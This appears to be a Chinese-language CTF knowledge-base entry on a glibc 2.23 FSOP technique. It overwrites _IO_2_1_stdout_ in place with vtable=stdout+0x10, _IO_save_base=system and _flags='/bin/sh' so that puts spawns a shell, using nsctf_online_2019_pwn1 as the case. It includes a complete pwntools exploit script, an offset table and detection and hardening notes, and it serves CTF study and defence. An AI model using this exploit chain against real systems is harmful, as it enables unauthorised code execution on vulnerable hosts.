---
id: binary-pwn-heap-stdout-inplace-vtable-xsputn-save-base-system
title: glibc 2.23 原地改写 stdout 伪造 vtable：vtable=stdout+0x10 让 xsputn 槽落到 _IO_save_base，_flags 写 /bin/sh 使 puts 变 system('/bin/sh')
type: scenario
domain: binary
path: binary/pwn/heap
technique: stdout-inplace-fake-vtable-xsputn-savebase-system
aliases:
- stdout 原地伪造 vtable
- _IO_save_base 存 system
- xsputn 槽复用 _IO_save_base
- vtable=stdout+0x10
- puts 变 system
- nsctf_online_2019_pwn1
- FSOP 2.23
tags:
- pwn
- heap
- fsop
- stdout
- vtable
- io-file
- system
- glibc-2.23
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V704
  verified_at: '2026-11-13T22:13:13+08:00'
  notes: 已对照原文与图16-21核对：nsctf_online_2019_pwn1 第二阶段，edit 负下标 -16 经 bss stdout 指针写入 _IO_2_1_stdout_，payload _flags=/bin/sh、+0x48 _IO_save_base=system、+0x88 _lock=0x3c6780、+0xd8 vtable=stdout+0x10；vtable+0x38 即 +0x48 命中，_IO_jump_t.__xsputn 偏移 0x38 与原文一致，glibc 2.23 边界与原文『2.23 以上不可用』一致。修正 PoC：原 staging 里 -0x10/0xa0/0xf0 以十六进制字符串发给 scanf("%d") 会被解析为 0，已改为 -16/160/240 与原文 exp 一致；写入原语描述已改为准确的『负下标取到 bss 中 stdout 指针后直接写入 stdout 结构』。未复跑。
---

## 一句话结论

在 glibc 2.23（无 `_IO_vtable_check`）的堆题里，若能把 `_IO_2_1_stdout_` 结构体整体改写，可以不另造 FILE、直接原地伪造 vtable：把 `vtable` 设为 `stdout+0x10`，则 `puts` 经 `_IO_sputn` 取 `vtable+0x38` 的 `__xsputn` 槽时，实际命中的是 `stdout+0x48` 的 `_IO_save_base` 字段——在该字段写入 `system`，同时把 `_flags` 写成字符串 `/bin/sh\0`（保留 `_lock` 为合法值），`puts` 调用 `__xsputn(FILE*, ...)` 的第一个参数就是 stdout 指针，于是等价于执行 `system("/bin/sh")` 拿 shell。

## 原理

- **puts 的虚调用路径**：`puts` → `_IO_sputn(stdout, str, len)` → 取 `stdout->vtable->__xsputn`（`_IO_jump_t` 中偏移 `0x38`）→ `_IO_new_file_xsputn` → 后续 overflow/write。虚调用使用 vtable 中固定偏移的函数指针，vtable 指针本身就是一个可被改写的 qword。
- **原地 vtable 的算术**：若把 `stdout->vtable` 改成 `stdout + 0x10`，虚调用取的是 `(stdout+0x10)+0x38 = stdout+0x48`。而 `_IO_FILE` 结构里 `0x48` 正是 `_IO_save_base` 字段；把该字段写成 `system` 地址，`__xsputn` 槽就“指向”了 `system`。
- **第一个参数即 FILE 指针**：`_IO_sputn(f, s, n)` 展开为 `(f->vtable->__xsputn)(f, s, n)`，第一个参数是 `stdout` 指针。把 `_flags`（偏移 `0x00`）写成 `/bin/sh\0`，`system(stdout)` 读到的字符串就是 `/bin/sh`，从而执行 `system("/bin/sh")`。
- **必须保留 `_lock`**：`puts` 入口先执行 `_IO_acquire_lock(stdout)`，会访问 `stdout->_lock`（偏移 `0x88`）；若整体覆盖时把该字段写坏（0 或非法指针），程序在到达虚调用前就会崩溃。payload 中要把 `_lock` 写回原值（如 `_IO_stdfile_1_lock`），其余字段用 0 填充即可。
- **版本边界**：该手法在 glibc 2.23 有效；2.24+ 引入 `_IO_vtable_check`，会校验 vtable 指针必须落在 `__libc_IO_vtables` 合法区间，原地伪造的 `stdout+0x10` 会被拒绝，需要改用合法 vtable 段内偏移（house of cat/emma 等）。
- **前置泄露**：整体改写前需要 libc 基址（`system`、`_IO_2_1_stdout_`、`_IO_stdfile_1_lock`）。本题先用 IO leak：只改 `_flags=0xfbad1887`、清零三个读指针、把 `_IO_write_base` 最低字节改小，借一次 `puts` 把 `[write_base, write_ptr)` 之间的 libc 指针打印出来。
- **写入原语**：案例用 edit 的负下标：`read(0, qword_2020A0[v1], nbytes)` 在 `v1=-0x10`（即 `-16`）时，取到 chunk 指针数组前方 bss 中存放的 `stdout` 指针（值为 `_IO_2_1_stdout_`），`read` 因此直接写入 libc 的 stdout 结构；任意写/FSOP 分配同样适用。

## 触发条件

- 目标为 glibc 2.23（保留无校验的 vtable；2.24+ 该路径失效）。
- 存在可写 `_IO_2_1_stdout_` 结构的原语（负下标越界、任意写、tcache/fastbin 投毒到 stdout 附近等）。
- 程序在改写后会调用 `puts`/`printf`/`fwrite` 等会走 `__xsputn` 的 stdio 输出函数。
- 已知 libc 版本与 `system`、`_IO_2_1_stdout_`、`_IO_stdfile_1_lock` 偏移（可由前一步 IO leak 得到基址）。
- payload 能保留 `_lock` 原值且不破坏 `_IO_acquire_lock` 所需的字段。

## 利用步骤

1. 先用 IO leak 拿 libc：把 `_IO_2_1_stdout_` 的 `_flags` 改为 `0xfbad1887`（或 `0xfbad1800`）、清零 `_IO_read_ptr/_read_end/_read_base`、把 `_IO_write_base` 最低字节改小，触发一次 `puts`，从输出中截取 `0x7f` 结尾的指针减去目标 libc 偏移得到 `libc_base`。
2. 计算 `system = libc_base + libc.sym['system']`、`stdout = libc_base + libc.sym['_IO_2_1_stdout_']`、`lock = libc_base + libc.sym['_IO_stdfile_1_lock']`。
3. 构造整块 payload（按 `_IO_FILE` 偏移）：`0x00` 写 `b'/bin/sh\x00'`；`0x08`–`0x40` 清零；`0x48`（`_IO_save_base`）写 `system`；`0x88`（`_lock`）写回合法锁地址；`0xd8`（`vtable`）写 `stdout + 0x10`；其余字段 0。
4. 用负下标越界/任意写把 payload 写进 `_IO_2_1_stdout_`。
5. 触发 `puts`（菜单提示即可）：`puts` 取 `vtable+0x38 = stdout+0x48 = system`，以 stdout 指针为参数执行 `system("/bin/sh")`，拿到 shell。

## PoC

```python
from pwn import *
context.arch = 'amd64'
libc = ELF('/lib/x86_64-linux-gnu/libc-2.23.so')
p = process('./pwn')

# 1) IO leak：改 _flags/读指针/_IO_write_base 低字节，puts 泄 libc
p.sendlineafter(b'5.exit\n', b'1')
p.sendlineafter(b'Input the size:\n', str(0x100))
p.sendafter(b'Input the content:\n', b'a')
pl = p64(0xfbad1887) + p64(0)*3 + b'\x00'
p.sendlineafter(b'5.exit\n', b'4')            # edit(-0x10, 0xa0, pl)
p.sendlineafter(b'Input the index:\n', b'-16')  # scanf("%d") 只认十进制
p.sendlineafter(b'Input size:\n', b'160')
p.sendafter(b'Input new content:\n', pl)
libc_base = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x3c36e0
system = libc_base + libc.sym['system']
stdout = libc_base + libc.sym['_IO_2_1_stdout_']
lock   = libc_base + 0x3c6780

# 2) 原地伪造 stdout：_flags=/bin/sh, _IO_save_base=system, _lock 合法, vtable=stdout+0x10
pl = flat([
    b'/bin/sh\x00',
    p64(0)*8,
    system,          # +0x48 _IO_save_base（被 xsputn 槽 0x38 命中）
    p64(0)*6,
    p64(0),
    lock,            # +0x88 _lock，必须保持合法
    p64(0),
    p64(0)*8,
    stdout + 0x10,   # +0xd8 vtable
])
p.sendlineafter(b'5.exit\n', b'4')
p.sendlineafter(b'Input the index:\n', b'-16')
p.sendlineafter(b'Input size:\n', b'240')
p.sendafter(b'Input new content:\n', pl)
p.interactive()   # 下一次 puts 触发 system('/bin/sh')
```

```text
偏移速查（x86_64 _IO_FILE）：
+0x00 _flags        +0x08 _IO_read_ptr   +0x10 _IO_read_end
+0x18 _IO_read_base +0x20 _IO_write_base +0x28 _IO_write_ptr
+0x30 _IO_write_end +0x38 _IO_buf_base   +0x40 _IO_buf_end
+0x48 _IO_save_base +0x88 _lock          +0xd8 vtable
_IO_jump_t.__xsputn 在 vtable 中的偏移 = 0x38
```

## 变体与关联

- **变体（其他输出函数）**：`printf`、`fwrite`、`fputs` 等最终也走 `_IO_sputn`/`__xsputn`，同样能触发；只要程序在改写后有任何 stdout 输出即可。
- **变体（槽位放 one_gadget）**：不写 `/bin/sh`，把 one_gadget 放到目标槽并满足其约束，也可拿 shell；`_flags` 则需保持合法。
- **变体（后续 glibc）**：2.24+ 有 `_IO_vtable_check`，需把 vtable 指向合法 `__libc_IO_vtables` 段内的偏移（如 `_IO_str_jumps-0x8` 命中 `_IO_str_finish`、`_IO_wfile_jumps+0x10` 走 wide 路径），参见 [[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]、[[binary-pwn-heap-leakless-mp-tcache-bins-stdout-fsop]]。
- **关联**：[[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]（同题第一步 IO leak 的通用手法）、[[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]]（另一种伪造 FILE + vtable→system 的 FSOP，经 `_IO_list_all`/exit flush 触发）、[[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]（同文另一道 de1ctf_2019_weapon，同属无 show IO leak+fastbin dup，但收尾是 malloc_hook/realloc/one_gadget）。
- **边界**：glibc ≥2.24 的 vtable 校验、`_lock` 被写坏、改写后不再有 stdio 输出、或无法定位 `_IO_2_1_stdout_`/libc 基址时，本链不成立。

## 检测与防御

- **检测（CTF/审计）**：监控对 `_IO_2_1_stdout_` 的异常写入（`_flags` 出现 `/bin/sh` 或 `0xfbad18xx`、`vtable` 指向 libc 内非 `__libc_IO_vtables` 地址）；进程在 `_IO_acquire_lock`/`__xsputn` 附近崩溃或异常执行 `system`。
- **加固（现实软件）**：使用较新 glibc（2.24+ 的 `_IO_vtable_check`）；启用 Full RELRO 与 ASLR；避免堆越界/负下标写；对 FILE 结构所在 libc 页做只读页保护或 CFI。
- **CTF 防守**：升级 libc、移除负下标/任意写原语；或在 AWD 中 patch 越界写与 `_IO_2_1_stdout_` 可达性。
